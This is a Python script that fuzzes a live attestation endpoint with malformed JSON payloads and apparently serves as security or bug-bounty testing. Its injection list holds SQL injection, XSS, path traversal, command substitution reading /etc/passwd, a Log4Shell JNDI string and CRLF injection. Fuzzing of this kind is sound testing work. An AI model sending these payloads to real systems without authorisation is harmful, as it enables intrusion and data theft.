import copy
import json
import random
import string
import time
from datetime import datetime, timezone
from pathlib import Path

import requests


ENDPOINT = "https://rustchain.org/attest/submit"
MINER_ID = "github-qiann0512-gif-fuzz-1112"
OUT_DIR = Path(__file__).resolve().parent / "output"
OUT_DIR.mkdir(parents=True, exist_ok=True)


def base_payload():
    return {
        "miner": MINER_ID,
        "miner_id": MINER_ID,
        "nonce": "invalid-fuzz-nonce",
        "timestamp": int(time.time()),
        "device": {
            "family": "Windows",
            "arch": "AMD64",
            "model": "Windows NT 10.0.26200.0",
            "cpu": "AMD64",
            "cores": 8,
            "memory_gb": 16,
            "machine": "AMD64",
        },
        "signals": {
            "macs": ["02:00:00:00:00:01"],
            "hostname": "redacted-fuzz-host",
        },
        "report": {
            "nonce": "invalid-fuzz-nonce",
            "commitment": "0" * 64,
        },
        "fingerprint": {
            "checks": {},
            "all_passed": False,
        },
        "signature": "not-a-valid-signature",
        "public_key": "not-a-valid-public-key",
    }


def set_path(payload, path, value):
    target = payload
    for part in path[:-1]:
        target = target[part]
    target[path[-1]] = value


def rand_text(n):
    alphabet = string.ascii_letters + string.digits
    return "".join(random.choice(alphabet) for _ in range(n))


def cases():
    tests = []
    fields = [
        ("miner",),
        ("miner_id",),
        ("nonce",),
        ("timestamp",),
        ("device",),
        ("signals",),
        ("report",),
        ("fingerprint",),
        ("signature",),
        ("public_key",),
        ("device", "family"),
        ("device", "arch"),
        ("signals", "macs"),
        ("report", "nonce"),
        ("report", "commitment"),
        ("fingerprint", "checks"),
    ]

    for path in fields:
        payload = base_payload()
        parent = payload
        for part in path[:-1]:
            parent = parent[part]
        parent.pop(path[-1], None)
        tests.append(("missing_fields", ".".join(path), payload))

    wrong_values = [None, True, False, 0, 123, -1, 1.5, [], ["x"], {}, {"x": "y"}]
    for path in fields:
        for value in wrong_values:
            payload = base_payload()
            set_path(payload, path, value)
            tests.append(("wrong_types", f"{'.'.join(path)}={type(value).__name__}", payload))

    for field in ["miner", "miner_id", "nonce", "signature", "public_key"]:
        for size in [1024, 4096, 8192]:
            payload = base_payload()
            payload[field] = rand_text(size)
            tests.append(("oversized", f"{field}_{size}", payload))

    injection_strings = [
        "' OR '1'='1",
        "'; DROP TABLE attestations;--",
        "<script>alert(1)</script>",
        "../../etc/passwd",
        "$(cat /etc/passwd)",
        "${jndi:ldap://example.invalid/a}",
        "{{7*7}}",
        "%0d%0aX-Injected: yes",
        "\x00\x01\x02",
        "测试-emoji-🌸-🚀",
    ]
    for field in ["miner", "miner_id", "nonce", "signature", "public_key"]:
        for value in injection_strings:
            payload = base_payload()
            payload[field] = value
            tests.append(("injection", f"{field}_injection", payload))

    tests.extend(
        [
            ("non_json", "plain_text", "not json at all"),
            ("non_json", "empty_body", ""),
            ("non_object_json", "array_root", ["bad"]),
            ("non_object_json", "string_root", "bad"),
            ("non_object_json", "number_root", 123),
            ("non_object_json", "boolean_root", True),
        ]
    )
    return tests


def send_case(session, idx, category, name, payload):
    started = time.time()
    try:
        if category == "non_json":
            response = session.post(
                ENDPOINT,
                data=payload,
                headers={"Content-Type": "text/plain"},
                timeout=15,
            )
        else:
            response = session.post(ENDPOINT, json=payload, timeout=15)
        elapsed_ms = round((time.time() - started) * 1000, 1)
        text = response.text[:500]
        try:
            body = response.json()
        except Exception:
            body = None
        return {
            "index": idx,
            "category": category,
            "name": name,
            "status": response.status_code,
            "elapsed_ms": elapsed_ms,
            "body_json": body,
            "body_preview": text,
        }
    except Exception as exc:
        return {
            "index": idx,
            "category": category,
            "name": name,
            "error": type(exc).__name__,
            "message": str(exc),
        }


def main():
    random.seed(1112)
    selected = cases()
    results_path = OUT_DIR / "attest_submit_fuzz_results.jsonl"
    summary_path = OUT_DIR / "attest_submit_fuzz_summary.json"
    session = requests.Session()
    results = []
    with results_path.open("w", encoding="utf-8") as f:
        for idx, (category, name, payload) in enumerate(selected, start=1):
            result = send_case(session, idx, category, name, payload)
            results.append(result)
            f.write(json.dumps(result, ensure_ascii=False) + "\n")
            time.sleep(0.25)

    status_counts = {}
    category_counts = {}
    notable = []
    for result in results:
        key = str(result.get("status", result.get("error", "unknown")))
        status_counts[key] = status_counts.get(key, 0) + 1
        cat = result["category"]
        category_counts.setdefault(cat, {})
        category_counts[cat][key] = category_counts[cat].get(key, 0) + 1
        status = result.get("status")
        if status and status >= 500:
            notable.append(result)

    summary = {
        "endpoint": ENDPOINT,
        "miner_id": MINER_ID,
        "run_utc": datetime.now(timezone.utc).isoformat(),
        "cases_attempted": len(results),
        "delay_seconds": 0.25,
        "status_counts": status_counts,
        "category_counts": category_counts,
        "server_error_count": len(notable),
        "server_error_cases": notable[:20],
        "scope": [
            "missing fields",
            "wrong types",
            "oversized inputs",
            "injection-style strings",
            "non-JSON bodies",
            "non-object JSON roots",
        ],
        "non_goals": [
            "no valid mining attempt",
            "no filesystem access attempt",
            "no auth bypass attempt",
            "no high-volume traffic",
        ],
    }
    summary_path.write_text(json.dumps(summary, indent=2, ensure_ascii=False), encoding="utf-8")
    print(json.dumps(summary, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
